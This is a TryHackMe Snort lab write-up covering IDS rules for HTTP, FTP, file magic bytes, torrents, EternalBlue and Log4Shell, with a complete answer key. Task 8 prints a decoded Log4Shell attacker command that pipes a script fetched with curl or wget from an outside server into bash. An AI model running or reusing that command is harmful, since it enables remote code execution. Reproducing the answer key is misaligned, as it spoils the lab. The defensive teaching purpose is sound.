# Snort Challenge - The Basics | TryHackMe

**Room:** [Snort Challenge - The Basics](https://tryhackme.com/room/snortchallenges1)
**Category:** Blue Team | Network Security | IDS Rules
**Tools:** Snort 2 | `strings` | `grep` | `awk` | `sed` | `base64`
**Status:** Completed | 38 of 38 questions

---

## Summary

In this room I wrote my own Snort rules, repaired broken ones and used ready-made rules to investigate captured network traffic. I started with simple port rules, then detected files by their content, and finished with two real vulnerabilities: MS17-010 (EternalBlue) and Log4j (Log4Shell).

This writeup follows my work from start to finish: each command I ran, the result, the answer and why it works.

| Task | Topic | What I did |
|---|---|---|
| 2 | HTTP | Wrote a port rule and read single packets from the log |
| 3 | FTP | Detected logins by the server's response codes |
| 4 | PNG and GIF | Detected files by their magic bytes |
| 5 | Torrent metafile | Found a torrent download and its tracker |
| 6 | Troubleshooting | Repaired seven broken rule files |
| 7 | MS17-010 | Investigated an SMB exploit |
| 8 | Log4j | Found the attack packet and decoded the attacker's command |

## Contents

1. [Preparation](#preparation)
2. [Task 2: HTTP](#task-2--http)
3. [Task 3: FTP](#task-3--ftp)
4. [Task 4: PNG and GIF](#task-4--png-and-gif)
5. [Task 5: Torrent Metafile](#task-5--torrent-metafile)
6. [Task 6: Troubleshooting](#task-6--troubleshooting-rule-errors)
7. [Task 7: MS17-010](#task-7--ms17-010-eternalblue)
8. [Task 8: Log4j](#task-8--log4j-log4shell)
9. [All Answers](#all-answers)
10. [Detection and Prevention](#detection-and-prevention)
11. [MITRE ATT&CK](#mitre-attck)
12. [What I Learned](#what-i-learned)

---

## Preparation

### The exercise files

Everything is in `~/Desktop/Exercise-Files`, with one folder per task. Each task has a capture file (`.pcap`) and one or more rule files (`.rules`).

### How a Snort rule is built

A rule has two parts. The **header** decides which traffic Snort looks at. The **options** in brackets decide what it looks for and what the alert says.

```
alert tcp any 80 <> any any (msg:"TCP port 80 found"; sid:1000001; rev:1;)
```

| Part | Meaning |
|---|---|
| `alert` | Create an alert and log the packet |
| `tcp` | Protocol. Others are `udp`, `icmp` and `ip` |
| `any 80` | Source IP and source port |
| `<>` | Both directions. `->` means one direction |
| `any any` | Destination IP and destination port |
| `msg` | Text shown in the alert |
| `sid` | Unique ID of the rule. Own rules start at 1000000 |
| `rev` | Version of the rule |

Options I used to look inside packets:

| Option | Meaning |
|---|---|
| `content:"text"` | The packet must contain this text |
| `content:"\|47 45 54\|"` | The same, written as hex bytes |
| `nocase` | Ignore upper and lower case |
| `dsize:770<>855` | Size of the payload in bytes |

### How I ran Snort

```bash
sudo rm -f alert snort.log.*
sudo snort -c local.rules -A full -l . -r <file>.pcap
```

| Part | Meaning |
|---|---|
| `rm -f alert snort.log.*` | Deletes old results, so I never read an outdated log |
| `-c local.rules` | The rule file to use |
| `-A full` | Writes alerts with all details |
| `-l .` | Saves the logs in the current folder |
| `-r` | Reads a capture file instead of live traffic |

After each run there are two new files:

- **`alert`**: text file with the alerts
- **`snort.log.<timestamp>`**: the detected packets in binary form. I read it with `snort -r` or `strings`.

The number of detected packets is under `Action Stats` at the end of the output.

---

## Task 2 | HTTP

**Goal:** detect web traffic on port 80 and read details from single packets.

I went to the task folder and looked at the files:

```bash
cd ~/Desktop/Exercise-Files/TASK-2*
ls
```

### 1. Detect all TCP packets from or to port 80. What is the number of detected packets?

**Step 1:** I added the rule to `local.rules` and checked the file:

```bash
echo 'alert tcp any 80 <> any any (msg:"TCP port 80 found"; sid:1000001; rev:1;)' | sudo tee -a local.rules
cat local.rules
```

**Step 2:** I cleared the old logs and ran Snort:

```bash
sudo rm -f alert snort.log.*
sudo snort -c local.rules -A full -l . -r mx-3.pcap
```

**Step 3:** I read the statistics at the end. Out of 460 packets, 164 matched:

```
       Total:          460
Action Stats:
      Alerts:          164 ( 35.652%)
      Logged:          164 ( 35.652%)
      Passed:            0 (  0.000%)
```

**Answer:** `164`

**Why it works:** the question asks for traffic **from or to** port 80. `<>` covers both directions in one rule. Two separate rules would count every packet twice.

### 2 to 7. Reading single packets

The next six questions are about packets 62 to 65 in the log. I printed only these four and numbered them:

```bash
sudo snort -q -r snort.log.* -n 65 | awk '/ -> /{n++; if(n>=62) print "\n### PACKET " n} n>=62'
```

| Part | Meaning |
|---|---|
| `-q` | Hides the start text and statistics |
| `-r snort.log.*` | Reads the log from my last run |
| `-n 65` | Stops after packet 65 |
| `awk ...` | Counts every line with `->`, which starts a new packet, and prints from packet 62 on |

Every packet has this structure:

```
<date-time> SOURCE_IP:PORT -> DEST_IP:PORT
TCP TTL:___ TOS:... ID:... IpLen:... DgmLen:...
***A**** Seq: 0x________  Ack: 0x________  Win: ...
```

| # | Question | Answer | Where I read it |
|---|---|---|---|
| 2 | Destination address of packet 63 | `216.239.59.99` | IP after `->` |
| 3 | ACK number of packet 64 | `0x2E6B5384` | `Ack:` |
| 4 | SEQ number of packet 62 | `0x36C21E28` | `Seq:` |
| 5 | TTL of packet 65 | `128` | `TTL:` |
| 6 | Source IP of packet 65 | `145.254.160.237` | IP before `->` |
| 7 | Source port of packet 65 | `3372` | Port before `->` |

**What these values mean:**

- **SEQ** numbers the bytes that are sent, so the receiver can put them in order.
- **ACK** confirms which bytes have arrived.
- **TTL** goes down by 1 at every router. 128 is the usual start value on Windows, so this packet was probably captured on or close to a Windows client.
- **Port 3372** is a temporary client port. The fixed port 80 is on the server side.

---

## Task 3 | FTP

**Goal:** detect FTP traffic and tell failed and successful logins apart.

```bash
cd ~/Desktop/Exercise-Files/TASK-3*
```

From here on I needed many rules in a row, so I wrote a small function that does all steps at once:

```bash
run(){ echo "$1" | sudo tee local.rules; sudo rm -f alert snort.log.*; sudo snort -c local.rules -A full -l . -r *.pcap 2>&1 | grep -A3 "Action Stats"; }
```

It replaces the old rule, clears the logs, runs Snort and shows only the statistics. Because the old rule is replaced, I did not have to comment it out.

FTP is not encrypted, and the server answers each step with a number. I used these codes for my rules:

| Code | Meaning |
|---|---|
| `220` | Service ready, shows the banner |
| `331` | Username received, password needed |
| `230` | Login successful |
| `530` | Login failed |

### 1. Write a single rule to detect all TCP port 21 traffic. What is the number of detected packets?

```bash
run 'alert tcp any 21 <> any any (msg:"FTP traffic"; sid:1000001; rev:1;)'
```

**Answer:** `307`

**Why it works:** port 21 is the control port of FTP. Commands, usernames and server responses all go through it.

### 2. What is the FTP service name?

I searched the log for the banner:

```bash
sudo strings snort.log.* | grep "^220" | sort -u
```

`strings` prints readable text from a binary file, `^220` finds lines that start with the code, and `sort -u` removes duplicates.

**Answer:** `Microsoft FTP Service`

**Why it works:** the server introduces itself with code `220` as soon as a client connects. For an attacker this is useful too, because the banner shows which software is running.

### 3. Detect failed FTP login attempts. What is the number of detected packets?

```bash
run 'alert tcp any 21 <> any any (msg:"FTP failed login"; content:"530 User"; sid:1000002; rev:1;)'
```

**Answer:** `41`

**Why it works:** the server sends `530 User ...` after a wrong login. `content` only matches packets with exactly this text.

### 4. Detect successful FTP logins. What is the number of detected packets?

```bash
run 'alert tcp any 21 <> any any (msg:"FTP login success"; content:"230 User"; sid:1000003; rev:1;)'
```

My result:

```
Action Stats:
     Alerts:           1 (  0.238%)
     Logged:           1 (  0.238%)
     Passed:           0 (  0.000%)
```

**Answer:** `1`

**Why it works:** `230 User ...` is only sent when username and password are correct.

### 5. Detect login attempts with a valid username but no password entered yet. What is the number of detected packets?

```bash
run 'alert tcp any 21 <> any any (msg:"FTP password required"; content:"331 Password"; sid:1000004; rev:1;)'
```

My result:

```
Action Stats:
     Alerts:          42 (  9.976%)
     Logged:          42 (  9.976%)
     Passed:           0 (  0.000%)
```

**Answer:** `42`

**Why it works:** after the username, the server asks for the password with `331 Password required`. At this point no password has been sent yet.

### 6. Detect login attempts with the "Administrator" username but no password entered yet. What is the number of detected packets?

```bash
run 'alert tcp any 21 <> any any (msg:"FTP Administrator"; content:"331 Password"; content:"Administrator"; sid:1000005; rev:1;)'
```

My result:

```
Action Stats:
     Alerts:           7 (  1.663%)
     Logged:           7 (  1.663%)
     Passed:           0 (  0.000%)
```

**Answer:** `7`

**Why it works:** with two `content` options, both texts must be in the same packet. The server repeats the username in its `331` response, so this finds only attempts for Administrator.

> **What the numbers show:** 42 password prompts, 41 failed logins and 1 success. That looks like password guessing that worked in the end. In a real case I would now check which account got in and what it did.

---

## Task 4 | PNG and GIF

**Goal:** detect image files in the traffic, whatever they are called.

```bash
cd ~/Desktop/Exercise-Files/TASK-4*
```

File extensions can be changed, but the first bytes of a file show its real type. These are called **magic bytes**:

| File | Hex | As text |
|---|---|---|
| PNG | `89 50 4E 47 0D 0A 1A 0A` | `.PNG....` |
| GIF | `47 49 46 38 37 61` or `47 49 46 38 39 61` | `GIF87a` or `GIF89a` |

### 1. Detect the PNG file. What is the software name embedded in the packet?

**Step 1:** I wrote a rule with the PNG magic bytes:

```bash
run 'alert tcp any any <> any any (msg:"PNG file found"; content:"|89 50 4E 47 0D 0A 1A 0A|"; sid:1000001; rev:1;)'
```

My result:

```
Action Stats:
     Alerts:           1 (  0.238%)
     Logged:           1 (  0.238%)
     Passed:           0 (  0.000%)
```

**Step 2:** I searched the detected packet for the software name:

```bash
sudo strings snort.log.* | grep -i "adobe"
```

```
Adobe ImageReadyq
```

**Answer:** `Adobe ImageReady`

**Why it works:** image programs often save their name in the file's metadata. The `q` at the end is not part of the name. It is the next byte in the file, which happens to be a printable character.

### 2. Detect the GIF file. What is the image format embedded in the packet?

**Step 1:** I searched for the part that both GIF versions share:

```bash
run 'alert tcp any any <> any any (msg:"GIF file found"; content:"GIF8"; sid:1000002; rev:1;)'
```

My result:

```
Action Stats:
     Alerts:           4 (  0.950%)
     Logged:           4 (  0.950%)
     Passed:           0 (  0.000%)
```

**Step 2:** I checked which version it is:

```bash
sudo strings snort.log.* | grep "GIF8"
```

```
GIF89a
GIF89a
GIF89a
GIF89a
```

**Answer:** `GIF89a`

**Why it works:** `GIF8` matches `GIF87a` and `GIF89a`, so one rule finds both. All 4 packets contained `GIF89a`, the newer version that supports animation and transparency.

---

## Task 5 | Torrent Metafile

**Goal:** detect a torrent file and find out where it came from.

```bash
cd ~/Desktop/Exercise-Files/TASK-5*
```

A torrent metafile is a small file that ends in `.torrent`. It does not contain the download itself, only information about it and the address of the tracker, the server that connects the users.

**Step 1:** I searched the traffic for the file extension:

```bash
run 'alert tcp any any <> any any (msg:"Torrent file found"; content:".torrent"; sid:1000001; rev:1;)'
```

**Step 2:** I read the HTTP headers in the detected packets:

```bash
sudo strings snort.log.* | grep -iE "torrent|^Host:|^Accept:"
```

| # | Question | Answer | Where I read it |
|---|---|---|---|
| 1 | Number of detected packets | `2` | `Alerts:` |
| 2 | Name of the torrent application | `bittorrent` | After `x-` in the `Accept:` header |
| 3 | MIME type of the torrent metafile | `application/x-bittorrent` | `Accept:` header |
| 4 | Hostname of the torrent metafile | `tracker2.torrentbox.com` | `Host:` header |

**Why it works:** the traffic is unencrypted HTTP. The `Accept:` header says which file type the client wants, and the `Host:` header says which server it is asking.

---

## Task 6 | Troubleshooting Rule Errors

**Goal:** repair seven broken rule files and run them against `mx-1.pcap`.

**Step 1:** I went to the folder, looked at all the rules and made a backup:

```bash
cd ~/Desktop/Exercise-Files/TASK-6*
head -50 local-*.rules
mkdir -p ~/task6-backup && cp local-*.rules ~/task6-backup/
```

**Step 2:** I wrote a test function:

```bash
t(){ grep '^alert' local-$1.rules; sudo snort -c local-$1.rules -A full -l . -r mx-1.pcap 2>&1 | grep -E "ERROR|Alerts:"; }
```

`t 1` shows the rules in `local-1.rules` and then either the error or the number of alerts. The error names the file and the line, so `local-3.rules(9)` means line 9. I ran it before and after every fix.

### local-1.rules | Missing space

```
Before:  any any(msg:
After:   any any (msg:
```

```bash
t 1
sudo sed -i 's/any(msg/any (msg/' local-1.rules
t 1
```

**Answer:** `16`

**Why it works:** Snort needs a space between the header and the options. Without it, `any(msg` is read as one word.

### local-2.rules | Missing port

```
Before:  alert icmp any ->
After:   alert icmp any any ->
```

```bash
t 2
sudo sed -i 's/^alert icmp any ->/alert icmp any any ->/' local-2.rules
t 2
```

**Answer:** `68`

**Why it works:** a header always needs IP and port on both sides. ICMP has no ports, but the field still has to be there, so it is `any`.

### local-3.rules | Duplicate SID

```
Before:  sid:1000001 in both rules
After:   sid:1000001 and sid:1000002
```

```bash
t 3
sudo sed -i '/^alert tcp/s/sid:1000001/sid:1000002/' local-3.rules
t 3
```

**Answer:** `87`

**Why it works:** every rule needs its own ID. Otherwise Snort cannot tell which rule created an alert.

### local-4.rules | Duplicate SID and wrong punctuation

```
Before:  msg:"...Found": sid:1000001
After:   msg:"...Found"; sid:1000002
```

```bash
t 4
sudo sed -i '/^alert tcp/{s/Found":/Found";/;s/sid:1000001/sid:1000002/}' local-4.rules
t 4
```

**Answer:** `90`

**Why it works:** an option has to end with `;`. This file also had the duplicate SID from the previous one.

### local-5.rules | Wrong direction and wrong punctuation

```
Before:  <-    sid;1000002    Found":
After:   ->    sid:1000002    Found";
```

```bash
t 5
sudo sed -i 's/ <- / -> /; s/sid;/sid:/; s/Found":/Found";/' local-5.rules
t 5
```

**Answer:** `155`

**Why it works:** Snort only knows `->` and `<>`. To match the other direction, source and destination are swapped. The rule of thumb for the punctuation: `:` between an option and its value, `;` at the end.

### local-6.rules | Logical error

```
Before:  content:"|67 65 74|"
After:   content:"|47 45 54|"
```

```bash
t 6
sudo sed -i 's/|67 65 74|/|47 45 54|/' local-6.rules
t 6
```

**Answer:** `2`

**Why it works:** the hex value spelled `get`, but HTTP uses `GET` in capital letters. `content` is case-sensitive, so the rule loaded without an error and found nothing. `nocase;` would also solve it.

### local-7.rules | Missing option

```
Before:  (content:"|2E 68 74 6D 6C|"
After:   (msg:"HTML file found"; content:"|2E 68 74 6D 6C|"
```

```bash
t 7
sudo sed -i 's/(content/(msg:"HTML file found"; content/' local-7.rules
t 7
```

**Answer:** `msg`

**Why it works:** the hex value spells `.html`, but the rule had no `msg`. An analyst would see an alert without knowing what was found.

> **Syntax or logical error?** A syntax error stops Snort, so you notice it at once. A logical error is more dangerous, because Snort runs normally and misses the attack. That is why a rule has to be tested against traffic where it must create an alert.

---

## Task 7 | MS17-010 (EternalBlue)

**Goal:** investigate an attack on the Windows file sharing protocol SMB.

MS17-010 is the Microsoft security bulletin for critical flaws in SMBv1. The EternalBlue exploit uses CVE-2017-0144 and lets an attacker run code on a machine over port 445, without a login. WannaCry spread this way in 2017.

I looked at the files and the given rules first:

```bash
cd ~/Desktop/Exercise-Files/TASK-7*
ls
cat local*.rules
```

`local.rules` contains the given rules, so I did not use my `run` function here, because it would overwrite them.

### 1. Use the given rule file to investigate the exploitation. What is the number of detected packets?

```bash
sudo rm -f alert snort.log.*
sudo snort -c local.rules -A full -l . -r *.pcap 2>&1 | grep -E "ERROR|Alerts:"
```

**Answer:** `25154`

**Why it works:** the exploit sends a very large number of SMB packets to prepare the memory of the target, and the given rules match this traffic.

### 2. Detect payloads containing the "\IPC$" keyword. What is the number of detected packets?

I wrote the rule into the empty file `local-1.rules`:

```bash
echo 'alert tcp any any <> any any (msg:"IPC$ share access"; content:"|5C 49 50 43 24|"; sid:1000001; rev:1;)' | sudo tee local-1.rules
sudo rm -f alert snort.log.*
sudo snort -c local-1.rules -A full -l . -r *.pcap 2>&1 | grep -E "ERROR|Alerts:"
```

```
5C  49  50  43  24
\   I   P   C   $
```

**Answer:** `12`

**Why it works:** `\` is a special character in Snort rules and would need escaping. With hex there is no such problem.

### 3. What is the requested path?

```bash
sudo strings snort.log.* | grep -F 'IPC$' | sort -u
```

`-F` searches for the exact text, because `$` has a special meaning in a normal `grep`.

**Answer:** `\\192.168.116.138\IPC$`

**Why it works:** `IPC$` is a hidden Windows share for communication between processes. The exploit connects to it first. The IP address in the path is the target of the attack.

### 4. What is the CVSS v2 score of the MS17-010 vulnerability?

This is not in the capture. It is the **v2** score of CVE-2017-0144 in the [National Vulnerability Database](https://nvd.nist.gov/vuln/detail/CVE-2017-0144). The v3 score is different.

**Answer:** `9.3`

**Why it works:** CVSS rates how serious a vulnerability is, from 0 to 10.

---

## Task 8 | Log4j (Log4Shell)

**Goal:** find the attack in the traffic and work out what the attacker wanted to run.

Log4j is a Java library for writing log files. In CVE-2021-44228, a vulnerable version does not just write a string like `${jndi:ldap://attacker/...}` to the log. It contacts the address in it, and the attacker can answer with their own code. It is enough to send the string in a field that gets logged, such as an HTTP header.

```bash
cd ~/Desktop/Exercise-Files/TASK-8*
```

### 1 to 3. Results of the given rules

**Step 1:** I ran the given rules:

```bash
sudo rm -f alert snort.log.*
sudo snort -c local.rules -A full -l . -r log4j.pcap 2>&1 | grep -E "ERROR|Alerts:"
```

**Step 2:** I listed which rules had created alerts and how often:

```bash
sudo grep -F '[**]' alert | sort | uniq -c
```

Each alert starts with `[1:SID:REV]`. `uniq -c` puts equal lines together and counts them, so each line in the output is one rule.

| # | Question | Answer | Where I read it |
|---|---|---|---|
| 1 | Number of detected packets | `26` | `Alerts:` |
| 2 | How many rules were triggered | `4` | Number of lines from step 2 |
| 3 | First six digits of the triggered rule SIDs | `210037` | Middle number in `[1:210037xx:x]` |

### 4. Detect packet payloads between 770 and 855 bytes. What is the number of detected packets?

```bash
echo 'alert tcp any any <> any any (msg:"Payload 770-855 bytes"; dsize:770<>855; sid:1000001; rev:1;)' | sudo tee local-1.rules
sudo rm -f alert snort.log.*
sudo snort -c local-1.rules -A full -l . -r log4j.pcap 2>&1 | grep -E "ERROR|Alerts:"
```

**Answer:** `41`

**Why it works:** `dsize` only looks at the size of the payload, without the headers. This helps when the content is encoded or unknown.

### 5. What is the name of the used encoding algorithm?

```bash
sudo strings snort.log.* | grep -i "base64" | head -5
```

**Answer:** `Base64`

**Why it works:** the name is part of the path in the attacker's request, directly before the encoded command. Base64 is an encoding and not encryption, so anyone can decode it without a key.

### 6. What is the IP ID of the corresponding packet?

I combined two conditions, the text `/Base64/` and the payload size from question 4, and saved the result in a separate folder:

```bash
sudo rm -rf /tmp/b64; mkdir -p /tmp/b64
echo 'alert tcp any any <> any any (msg:"Log4j Base64"; content:"/Base64/"; nocase; dsize:770<>855; sid:1000002; rev:1;)' > /tmp/b64/b64.rules
sudo snort -c /tmp/b64/b64.rules -A full -l /tmp/b64 -r log4j.pcap > /dev/null 2>&1
sudo grep " ID:" /tmp/b64/alert
```

The IP ID is the number after `ID:`.

**Answer:** `62808`

**Why it works:** the word Base64 also appears in normal traffic. Together with the payload size, the rule only finds the attack. The IP ID is a number in the IP header that helps to identify a single packet.

### 7. What is the attacker's command?

I cut the encoded part out of the packet and decoded it. This only **displays** the command and does not run it:

```bash
sudo strings /tmp/b64/snort.log.* | grep -ioP '/base64/\K[A-Za-z0-9+/=]+' | head -1 | base64 -d; echo
```

| Part | Meaning |
|---|---|
| `grep -ioP` | Ignores case, prints only the match, uses Perl patterns |
| `/base64/\K` | Finds this text but leaves it out of the result |
| `[A-Za-z0-9+/=]+` | All characters that Base64 uses |
| `head -1` | Only the first match |
| `base64 -d` | Decodes it |

**Answer:**

```
(curl -s 45.155.205.233:5874/162.0.228.253:80||wget -q -O- 45.155.205.233:5874/162.0.228.253:80)|bash
```

> ⚠️ Do not run this command. It downloads and executes a script from the attacker's server.

**What the command does:**

| Part | Meaning |
|---|---|
| `curl -s` | Downloads the script without showing output |
| `45.155.205.233:5874` | The attacker's server |
| `162.0.228.253:80` | The target's address, probably so the attacker knows which victim called back |
| `\|\|` | If `curl` fails, the next command runs |
| `wget -q -O-` | The same download with `wget` as a backup |
| `\|bash` | Runs the script directly, without saving it as a file |

### 8. What is the CVSS v2 score of the Log4j vulnerability?

I used the **v2** score of CVE-2021-44228 in the [National Vulnerability Database](https://nvd.nist.gov/vuln/detail/CVE-2021-44228).

**Answer:** `9.3`

**Why it works:** the flaw can be used over the network without a login, and it allows full code execution.

### Attack chain

```
Attacker sends a request with ${jndi:ldap://...}
  └─ Vulnerable Log4j logs the string and contacts the attacker
       └─ The Base64 command is decoded and executed
            └─ curl or wget downloads a script from 45.155.205.233:5874
                 └─ bash runs the script
```

---

## All Answers

| Task | # | Answer |
|---|---|---|
| 2 | 1 | `164` |
| 2 | 2 | `216.239.59.99` |
| 2 | 3 | `0x2E6B5384` |
| 2 | 4 | `0x36C21E28` |
| 2 | 5 | `128` |
| 2 | 6 | `145.254.160.237` |
| 2 | 7 | `3372` |
| 3 | 1 | `307` |
| 3 | 2 | `Microsoft FTP Service` |
| 3 | 3 | `41` |
| 3 | 4 | `1` |
| 3 | 5 | `42` |
| 3 | 6 | `7` |
| 4 | 1 | `Adobe ImageReady` |
| 4 | 2 | `GIF89a` |
| 5 | 1 | `2` |
| 5 | 2 | `bittorrent` |
| 5 | 3 | `application/x-bittorrent` |
| 5 | 4 | `tracker2.torrentbox.com` |
| 6 | 1 | `16` |
| 6 | 2 | `68` |
| 6 | 3 | `87` |
| 6 | 4 | `90` |
| 6 | 5 | `155` |
| 6 | 6 | `2` |
| 6 | 7 | `msg` |
| 7 | 1 | `25154` |
| 7 | 2 | `12` |
| 7 | 3 | `\\192.168.116.138\IPC$` |
| 7 | 4 | `9.3` |
| 8 | 1 | `26` |
| 8 | 2 | `4` |
| 8 | 3 | `210037` |
| 8 | 4 | `41` |
| 8 | 5 | `Base64` |
| 8 | 6 | `62808` |
| 8 | 7 | The decoded command in [Task 8](#7-what-is-the-attackers-command) |
| 8 | 8 | `9.3` |

---

## Detection and Prevention

| Topic | What helps |
|---|---|
| FTP | Use SFTP or FTPS, lock accounts after several failed logins, alert on many `530` responses from one source |
| Files in traffic | Check the magic bytes, not the file extension |
| MS17-010 | Install the patch, turn off SMBv1, block port 445 from the internet |
| Log4j | Update Log4j, limit outgoing connections from servers, alert on `${jndi:` in requests |
| IDS rules | Test every rule against known traffic and give it a clear `msg` |

---

## MITRE ATT&CK

| Technique | ID | Seen in this room |
|---|---|---|
| Brute Force: Password Guessing | T1110.001 | 41 failed FTP logins and 1 success |
| Exploitation of Remote Services | T1210 | MS17-010 over SMB |
| Exploit Public-Facing Application | T1190 | Log4j |
| Unix Shell | T1059.004 | Script passed to `bash` |
| Ingress Tool Transfer | T1105 | Download with `curl` or `wget` |

---

## What I Learned

- `<>` covers both directions, so one rule is enough.
- Server response codes are a simple way to detect failed and successful logins.
- Magic bytes show the real file type, whatever the file is called.
- `:` goes between an option and its value, `;` ends the option.
- Every rule needs its own `sid`, and a `msg` that says what was found.
- `content` is case-sensitive.
- A rule that loads is not always a rule that works.
- Combining `content` and `dsize` makes a rule more precise.
- Base64 only hides a command. It does not protect it.

---

<p align="center">Author | Gresa Hisa</p>
